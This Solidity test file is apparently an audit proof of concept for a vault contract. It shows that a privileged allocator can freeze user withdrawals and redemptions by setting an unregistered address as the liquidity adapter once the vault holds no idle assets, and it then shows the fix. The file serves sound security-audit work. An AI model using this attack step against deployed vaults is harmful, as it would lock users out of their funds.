// SPDX-License-Identifier: GPL-2.0-or-later
pragma solidity ^0.8.0;

import "./BaseTest.sol";
import {AdapterMock} from "./mocks/AdapterMock.sol";

/// @title Finding1_PoC
/// @notice PoC: Allocator can freeze all user withdrawals via setLiquidityAdapterAndData
contract Finding1_PoC is BaseTest {
    AdapterMock adapter;
    address user;

    function setUp() public override {
        super.setUp();

        user = makeAddr("user");
        adapter = new AdapterMock(address(vault));

        // Register adapter via timelock
        vm.prank(curator);
        vault.submit(abi.encodeCall(IVaultV2.addAdapter, (address(adapter))));
        vault.addAdapter(address(adapter));

        increaseAbsoluteCap("id-0", type(uint128).max);
        increaseAbsoluteCap("id-1", type(uint128).max);
        increaseRelativeCap("id-0", WAD);
        increaseRelativeCap("id-1", WAD);

        // Fund user
        deal(address(underlyingToken), user, 10_000e18);
        vm.startPrank(user);
        underlyingToken.approve(address(vault), type(uint256).max);
        vm.stopPrank();
    }

    /// @notice Demonstrates: when idle=0, setting unregistered liquidity adapter blocks withdrawals
    function test_allocator_blocks_withdrawals() public {
        // --- SETUP: user deposits, allocator allocates ALL to adapter ---

        vm.prank(user);
        uint256 userShares = vault.deposit(1000e18, user);
        assertGt(userShares, 0, "user should have shares");

        // Allocator allocates ALL assets to adapter → vault idle = 0
        vm.prank(allocator);
        vault.allocate(address(adapter), hex"", 1000e18);
        assertEq(underlyingToken.balanceOf(address(vault)), 0, "vault idle should be 0");

        // Set adapter as liquidity adapter (legitimate)
        vm.prank(allocator);
        vault.setLiquidityAdapterAndData(address(adapter), hex"");

        // --- ATTACK: allocator sets UNREGISTERED address as liquidity adapter ---

        address maliciousAddr = address(0xDEAD);
        vm.prank(allocator);
        vault.setLiquidityAdapterAndData(maliciousAddr, hex"");

        assertEq(vault.liquidityAdapter(), maliciousAddr, "liquidityAdapter should be maliciousAddr");

        // --- VERIFY: withdraw reverts because idle=0 → exit() tries deallocateInternal(0xDEAD) → NotAdapter ---

        vm.prank(user);
        vm.expectRevert(ErrorsLib.NotAdapter.selector);
        vault.withdraw(100e18, user, user);

        // Also verify redeem path
        vm.prank(user);
        vm.expectRevert(ErrorsLib.NotAdapter.selector);
        vault.redeem(100e18, user, user);

        // --- FIX: owner can fix by re-setting liquidity adapter ---
        vm.prank(allocator);
        vault.setLiquidityAdapterAndData(address(adapter), hex"");

        // Now withdrawal works again
        vm.prank(user);
        vault.withdraw(100e18, user, user);
        assertGt(underlyingToken.balanceOf(user), 9000e18, "user should have withdrawn");
    }
}
